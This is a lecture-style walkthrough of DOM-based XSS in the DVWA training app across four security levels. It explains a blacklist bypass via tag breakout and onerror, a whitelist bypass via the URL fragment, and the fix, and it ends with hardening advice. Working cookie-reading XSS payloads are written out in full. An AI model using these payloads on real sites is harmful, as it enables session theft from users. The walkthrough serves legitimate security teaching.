# DVWA: DOM-Based XSS Walkthrough (Low to Impossible)

*By MD Shamsuzzoha. A lecture-style walkthrough.*

All payloads were tested on a local DVWA instance. Each finding was verified in the lab rather than assumed.

<br>

## Understanding the Difference First

Reflected XSS and DOM-based XSS are different vulnerabilities. The rest of this walkthrough builds on this distinction, so it is worth understanding clearly:

```text

Reflected XSS:

Browser → Sends URL to server → Server echoes it into HTML → Browser renders it

                                   ↑

                      Server sees everything, so it can block it

DOM XSS:

Browser → URL stays inside the browser

        → Its own JS reads it (document.location.href)

        → Builds HTML itself (document.write)

        → Executes it itself

                                   ↑

                       Server sees nothing.

                       Everything happens inside the browser.

```

In this challenge (`xss_d`, the DOM XSS module), the PHP files (`low.php`, `medium.php`, `high.php`, `impossible.php`) do not tell the full story. The vulnerable code is a small `<script>` block embedded in `index.php`.

For each level, we will examine two things:

1. The PHP level file
2. The JavaScript in `index.php`

The JavaScript remains **the same across all levels**. Only one variable changes.

The following terms are useful to know, particularly in interviews:

| Term   | Meaning                                                                     |
| ------ | --------------------------------------------------------------------------- |
| Source | Where attacker-controlled data comes from. Here: `document.location.href`   |
| Sink   | Where that data is used in a dangerous way. Here: `document.write()`        |

If there is no sanitization between the source and the sink, or if the sanitization can be bypassed, the result is DOM XSS.

<br>

# Level 1: LOW (No Protection)

## Code

```php

<?php

# No protections, anything goes

?>

```

## Annotated Version

```php

<?php                                  // PHP starts

# No protections, anything goes        // The developer notes that no validation is performed.

?>                                     // PHP ends

```

The PHP file is effectively empty apart from that comment. Whatever value is placed in `$_GET['default']` is not filtered.

---

## The Vulnerable JavaScript in `index.php`

### Annotated (Line by Line)

```html

<form name="XSS" method="GET">  // A form. The GET method places the default value in the URL.

    <select name="default">            // Dropdown starts

        <script>      // The JavaScript that contains the vulnerability

            if (document.location.href.indexOf("default=") >= 0) {   // Checks whether the URL contains "default="

                var lang = document.location.href.substring(...+8);    // SOURCE

                               // Creates lang from the URL

                                       // (8 = length of "default=")

                document.write("<option value='" + lang + "'>" // SINK
                                + decodeURI(lang) + "</option>");

                                     // Decodes encoded characters
                                           // and writes them directly into the HTML

                document.write("<option value='' disabled='disabled'>----</option>");

                                                     // Separator line

            }

            document.write("<option value='English'>English</option>");
             // Standard option

            document.write("<option value='French'>French</option>");
            // Standard option

            document.write("<option value='Spanish'>Spanish</option>");
             // Standard option

            document.write("<option value='German'>German</option>");
              // Standard option

        </script>

    </select>

    <input type="submit" value="Select" />
    // Submit button

 // (not required for the attack)

</form>

```

---

## The Vulnerability

These two lines are the cause:

```javascript

var lang = document.location.href.substring(document.location.href.indexOf("default=")+8);

document.write("<option value='" + lang + "'>" + decodeURI(lang) + "</option>");

```

- `document.location.href` is the full URL in the browser address bar, unchanged. The attacker controls it because the attacker builds the URL.

- `decodeURI(lang)` converts URL-encoded characters (`%3C`, `%3E`, and so on) back into `<` and `>`.

- `document.write(...)` inserts the string directly into the page as HTML.

If the string contains:

```html

<script>

```

the browser treats it as a real `<script>` tag and executes it.

An attacker can therefore create a URL containing a `<script>` tag and send it to a victim through a link or any other channel. When the victim opens the URL, the script runs.

---

## Proof of Concept

```text

http://target/vulnerabilities/xss_d/?default=<script>/* evil JS */</script>

```

The payload used during testing displays the victim's own cookie in a banner:

```text

?default=<script>var d=document.createElement('div');d.style='position:fixed;top:0;left:0;right:0;background:crimson;color:white;padding:14px;font:bold 20px monospace;z-index:9999';d.textContent='PWNED by MD -- stolen cookie: '+document.cookie;document.documentElement.appendChild(d)</script>

```



The red banner at the top of the page displays the `PHPSESSID` cookie.

In a real attack, the script would send the cookie to the attacker's server using `fetch()` or `new Image().src`, and the victim would not see anything.

---

# Level 2: MEDIUM (A Blacklist Filter)

## Code Annotated

```php

<?php

// Checks whether input was provided

if ( array_key_exists( "default", $_GET ) && !is_null ($_GET['default']) ) {

    $default = $_GET['default'];      // Stores the value

    # Do not allow script tags

    if (stripos ($default, "<script") !== false) {

        // Blocks any input containing "<script"

        header ("location: ?default=English");

        exit;

    }

}

?>

```

## Where the Bug Is

This is a blacklist, and blacklists are unreliable:

`stripos($default, "<script")` checks for one specific string:

```text

<script

```

Results:

- `<script>` is blocked.
- A `<script>` tag is not the only way to execute JavaScript.

`index.php` is unchanged at this level, so a payload that contains **no `<script` string** but still executes JavaScript in the browser is enough.

---

## Payload Design: Escaping the Dropdown

The code writes:

```javascript

document.write(

"<option value='" + lang + "'>"

+ decodeURI(lang)

+ "</option>"

);

```

Our input therefore lands inside:

```html

<option>...</option>

```

The approach is to close the tags ourselves:

```html

</option></select>

```

The parser now treats the dropdown as finished, so we can inject arbitrary HTML.

Instead of `<script>`, we use:

```html

<img src=x onerror=...>

```

The `onerror` event executes JavaScript when the image fails to load, and the payload contains no `<script` string.

```text

?default=English</option></select><img src=x onerror=EVIL_JS_HERE>

```

---

### Test Payload Used

```text
?default=English</option></select><img src=x onerror="var d=document.createElement('div');d.style='position:fixed;top:0;left:0;right:0;background:crimson;color:white;padding:14px;font:bold 20px monospace;z-index:9999';d.textContent='PWNED by MD -- stolen cookie: '+document.cookie;document.documentElement.appendChild(d)">
```

### Screenshot

![[Pasted image 20261208053636.png]]

The red banner appears, and the remaining dropdown options (`----`, English, French, and so on) render as plain text on the page.

The `</select>` tag closed the dropdown, so the remaining `document.write()` calls could no longer place their output inside it. This confirms the breakout succeeded.

**Lesson:** Blacklist filtering, such as blocking `<script`, is not sufficient. There are many ways to execute JavaScript, including:

- `onerror`
- `onload`
- `onclick`
- `<svg onload=...>`
- `javascript:` URIs
- and others

<br>

# Level 3: HIGH (Whitelist with a Hidden Bypass)

## Code Annotated

```php
<?php

// Checks whether input was provided
if ( array_key_exists( "default", $_GET ) && !is_null ($_GET['default']) ) {

	# Whitelist the allowable languages
                                                     // This check uses a whitelist
                                                     // rather than a blacklist.

	switch ($_GET['default']) {                       // One of these four values
                                                     // must match

		case "French":
		case "English":
		case "German":
		case "Spanish":

			# ok                                     // Any of these four
                                                     // passes validation
			break;

		default:                                     // Any other value
                                                     // is redirected

			header ("location: ?default=English");
			exit;
	}
}

?>
```

At first glance, this appears secure, since only four values are accepted.

However, the whitelist does not cover the full input.

---

## The Real Problem: PHP Never Sees the Fragment

URLs have the following structure:

```text
https://site.com/page?default=English#<script>alert(1)</script>

                       └──── query string ────┘└─── fragment (hash) ───┘
                        This is sent          This is NEVER sent
                        to the server         to the server
```

The part after `#`, called the fragment identifier, stays in the browser. The browser does not include it in the HTTP request.

This is standard browser behavior. The fragment is normally used for in-page navigation, for example:

```text
#section2
```

---

The PHP code checks:

```php
switch($_GET['default'])
```

`$_GET['default']` never contains the fragment, because the fragment never reaches the server. PHP only sees:

```text
English
```

The validation passes, and the page loads normally.

---

The JavaScript in `index.php` reads the value differently:

```javascript
var lang = document.location.href.substring(...);
```

`document.location.href` returns the full URL shown in the address bar, including the fragment. JavaScript runs in the browser and can read it without making any request.

---

The data flow looks like this:

```text
                     ┌──────────── PHP (server) sees ────────────┐

URL: ?default=English #<script>alert(1)</script>

                     └──── This never reaches PHP ───────────────┘
                                      │
                                      ▼

             JS (document.location.href) reads everything,
                           including the hash

                                      │
                                      ▼

                   Inserted into document.write()
                              → EXECUTE
```

PHP's whitelist and JavaScript's input are **not the same data**. PHP sees only the query string, while JavaScript sees the entire URL.

This is a **source/sink mismatch**: the server and the browser define the input differently.

---

## Proof of Concept

First, the normal attack, which is blocked:

![[Pasted image 20261208053925.png]]

Next, the same attack with the payload moved into the fragment:

```text
?default=English#<script>var d=document.createElement('div');d.style='position:fixed;top:0;left:0;right:0;background:crimson;color:white;padding:14px;font:bold 20px monospace;z-index:9999';d.textContent='PWNED by MD -- stolen cookie: '+document.cookie;document.documentElement.appendChild(d)</script>
```

![[Pasted image 20261208053733.png]]

The whitelist is unchanged, and the four approved values still apply. The payload executes anyway.

The dropdown shows:

```text
English#
```

This confirms that the entire fragment entered the `lang` variable, was decoded, and was executed.

> **Interview point:**
> Client-side and server-side validation do not always see the same data. URL fragments, localStorage, postMessage, and similar browser-side sources are never seen by the server.

<br>

# Level 4: IMPOSSIBLE (Fix in the Client-Side Code)

## Code

```php
<?php

# Don't need to do anything, protection handled on the client side

?>
```

The PHP file contains only a comment.

The comment indicates that protection is handled on the client side. The fix is not in this file. It is in `index.php`.

---

## The Fix: Removing One Function Call

Inside `index.php`:

```php
$decodeURI = "decodeURI";

if ($vulnerabilityFile == 'impossible.php') {
	$decodeURI = "";              // Empty string at the impossible level
}
```

Later, in the JavaScript template:

```javascript
document.write("<option value='" + lang + "'>" + $decodeURI(lang) + "</option>");
```

PHP renders the JavaScript differently at each level:

| Level                 | Rendered JavaScript                                 |
| --------------------- | --------------------------------------------------- |
| low / medium / high   | `... + decodeURI(lang) + ...`                       |
| impossible            | `... + (lang) + ...` (no `decodeURI`, brackets only) |

---

## Why This Works

Suppose an attacker provides:

```text
%3Cscript%3E
```

This is the URL-encoded form of:

```html
<script>
```

### low / medium / high

```javascript
decodeURI("%3Cscript%3E")
```

returns:

```html
<script>
```

The browser parses the tag and executes it.

---

### impossible

```javascript
(lang)
```

This is only the variable, with no function call and no decoding. The value stays:

```text
%3Cscript%3E
```

It never becomes `<script>`. When `document.write()` receives it, the browser sees only literal text, with no `<` or `>` characters. The browser treats it as plain text rather than HTML, so nothing executes.

---



---

## Defense in Depth: Cookie Flags

At the Impossible level, `dvwa/includes/dvwaPage.inc.php` sets the session cookie with additional protections:

```php
if ($security_level == 'impossible') {

	$httponly = true;      // Prevents document.cookie from reading the cookie

	$samesite = "Strict";  // The browser does not send the cookie on cross-site requests
}
```

With `HttpOnly` set, `document.cookie` does not expose the session cookie, even if an attacker finds another XSS vulnerability.

This is an example of **defense in depth**: if one protection fails, another layer still applies.

---

# Summary

| Level      | Server-side Check               | Actual Weakness                                                                 | Working Payload                                          |
| ---------- | ------------------------------- | ------------------------------------------------------------------------------- | -------------------------------------------------------- |
| **Low**    | None                            | No validation                                                                   | `<script>alert(1)</script>`                              |
| **Medium** | Blacklist of the `<script` string | Tag breakout and the `onerror` event                                           | `English</option></select><img src=x onerror=...>`       |
| **High**   | Whitelist of four values        | The server never sees content after `#`, but JavaScript does                    | `English#<script>alert(1)</script>`                      |
| **Impossible** | None (empty file)           | `decodeURI()` is removed, so the raw payload never becomes `<` or `>`          | No working payload                                       |

---

# Production Recommendations

These recommendations apply to real production systems, not only to DVWA.

1. **Do not place user input into `document.write()` or `innerHTML`.**

    If you only need to display text, use:

    ```javascript
    element.textContent = value;
    ```

    This method never parses HTML. It only displays text.

2. **Do not rely on blacklist filtering such as blocking `<script`. Use whitelist validation and proper output encoding.**

    If a value must be placed into a dropdown:

    - Apply context-aware output encoding.
    - HTML-encode the value correctly.
    - Perform validation on both the client and the server.

3. **Ensure the browser and the server validate the same data.**

    Bugs of this kind often come from mismatches such as:

    ```text
    $_GET vs location.href
    ```

    Similar risks exist with:

    - URL fragments
    - postMessage
    - localStorage
    - document.referrer

    The server never sees these values, but JavaScript does.

4. **Deploy a Content Security Policy (CSP).**

    A policy such as:

    ```text
    script-src 'self'
    ```

    can block inline `<script>` tags and `onerror` handlers, even when an XSS filter is bypassed.

5. **Set cookie flags: `HttpOnly` and `SameSite=Strict` or `Lax`.**

    If XSS occurs, these flags add a layer of protection against session hijacking.

<br>

# Disclaimer

All testing in this document was performed on a local instance of **DVWA (Damn Vulnerable Web Application)**, which exists for learning and legal security practice.

Do not apply these techniques to production systems or third-party applications. Doing so is illegal.

Practice only in your own lab or within the authorized scope of CTFs and bug bounty programs.

---

